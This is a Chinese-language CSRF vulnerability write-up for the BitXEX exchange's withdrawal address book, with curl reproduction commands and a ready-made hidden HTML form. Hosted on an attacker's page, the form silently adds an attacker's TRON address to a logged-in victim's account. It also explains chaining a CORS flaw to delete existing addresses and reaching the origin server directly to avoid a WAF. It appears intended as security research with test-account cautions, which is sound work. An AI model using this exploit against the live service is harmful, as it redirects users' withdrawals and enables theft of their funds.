# BitXEX 提币地址簿 CSRF（跨站 form POST 静默改地址）

## 1. 结论
- 会话 Cookie：`token=<RS256 JWT>; Domain=.bitxex.cloud; Secure; SameSite=None; HttpOnly=false`
- 写接口：
  - `POST /pro/u/withdraw/address/add`（参数全在 query：coinType、chain、coinWallet、memo、name）
  - `POST /pro/u/withdraw/address/remove?ids=<id>`
- 服务端**只凭 Cookie 认证**，不校验 CSRF token、Origin、Referer，且参数走 query/form 绑定（JSON body 直接报 `invalid_coinType`）⇒ 任意第三方页面一个无预检的普通 form POST 就能完成写入。
- 后果：为受害者新增攻击者的 TRON 地址并删除其既有地址，后续提币可被导向攻击者（资金损失），亦可破坏其地址簿。

## 2. 前置
1. 受害者已在 `www.bitxex.cloud` 登录，浏览器持有上述 Cookie；
2. 攻击者准备一个合法 USDT-TRC20 地址（服务端不校验地址归属）；
3. 受害者访问攻击者控制的任意 origin 页面。

## 3. 复现
### 3.1 curl 确认服务端不校验来源（自建测试账号）
```bash
H='https://www.bitxex.cloud'
C='Cookie: token=<TEST_JWT>'
# 新增
curl -sS --noproxy '*' -X POST \
  "$H/pro/u/withdraw/address/add?coinType=USDT&chain=TRC20&coinWallet=<TEST_TRON_ADDR>&memo=&name=my-savings" \
  -H "$C" -H 'Origin: http://attacker.example' -H 'Referer: http://attacker.example/' \
  -H 'Content-Type: application/x-www-form-urlencoded'
→ {"code":0,"msg":"success","data":true}       # 真落库
# 回读
curl -sS --noproxy '*' "$H/pro/u/withdraw/address/list" -H "$C"
→ data 中出现 {"name":"my-savings","coinWallet":"<TEST_TRON_ADDR>",...}
# 删除
curl -sS --noproxy '*' -X POST "$H/pro/u/withdraw/address/remove?ids=<ID>" \
  -H "$C" -H 'Origin: http://attacker.example'
→ {"code":0,"msg":"success","data":true}
```
阴性对照：`Content-Type: application/json` 发同样参数 → `{"code":-1,"msg":"invalid_coinType"}`；`GET` → `405`。

### 3.2 浏览器跨站闭环（Playwright/真实 Chrome）
```html
<!-- 托管在攻击者 origin，无需 JS 读权限 -->
<div style="display:none">
  <iframe name="sink" id="sink"></iframe>
</div>
<form id="f" method="POST" target="sink"
      action="https://www.bitxex.cloud/pro/u/withdraw/address/add?coinType=USDT&chain=TRC20&coinWallet=<ATTACKER_TRON_ADDR>&memo=&name=x">
</form>
<script>document.getElementById('f').submit();</script>
```
- 跨源请求自动携带 `.bitxex.cloud` 的 SameSite=None Cookie；
- 响应 200，服务端状态改变；
- 独立 `curl` 用同一受害 Cookie 读 `address/list` 确认新条目存在。

若要删掉受害者既有地址，需要 id：可通过 `fetch('https://www.bitxex.cloud/pro/u/withdraw/address/list',{credentials:'include'})` 读取（该网关对任意 Origin 反射 ACAO 且 ACAC:true，见同库 `bitxex-cloud-cors-any-origin-reflection-credential-uc-pro`），再 form POST `remove?ids=<id>`；也可盲打少量 id。

## 4. 判据与对照
| 组 | 条件 | 结果 |
|---|---|---|
| A | victim cookie（SameSite=None）+ 跨站 form | 200，`code 0`，list 真出现 |
| B | cookie 改 SameSite=Lax | 三个写请求均 403 空体，list 不变 |
| C | 无 cookie | 403 |
| D | JSON body | `invalid_coinType`（只接受 query/form 绑定） |

> 该 CSRF 成立的关键正是 SameSite=None + 非 HttpOnly + 无 CSRF token/Origin 校验 + 参数 form 绑定。

## 5. 影响
- 静默替换/新增提币地址 → 用户下次提币可能直接打到攻击者地址（critical）；
- 静默删除既有地址 → 破坏性写操作、可致提币失败或误操作；
- 由于 Cookie 非 HttpOnly，任何同站/供应链 XSS 也能直接窃取 JWT（另一条路径，别混淆）。

## 6. 测试注意 / 回滚
- 只用一次性自建账号与测试地址；测后逐条 `remove?ids=` 清空，确认 list 为空；
- 不要提交真实提币，不要修改真实用户数据；
- 若目标有 WAF/代理，`--noproxy '*'` 直连源站，必要时 `--resolve www.bitxex.cloud:443:<源站IP>`。

## 7. 失败时的常见原因
1. 用了 `Content-Type: application/json` 发参数 → 服务端只接受 query/form 绑定，报 `invalid_coinType`。
2. 用 GET → 405；接口是 POST。
3. 浏览器测试时 Cookie 被改成 Lax/Strict（或用了隐私模式未登录）→ 403，会误判"无 CSRF"。
4. 跨站页面在 https 下请求 http 资源被混合内容拦截（本目标全 https，无此问题）。
5. 用 curl 测"跨站"其实不区分 SameSite，必须用真实浏览器验证 SameSite=None 的实际放行。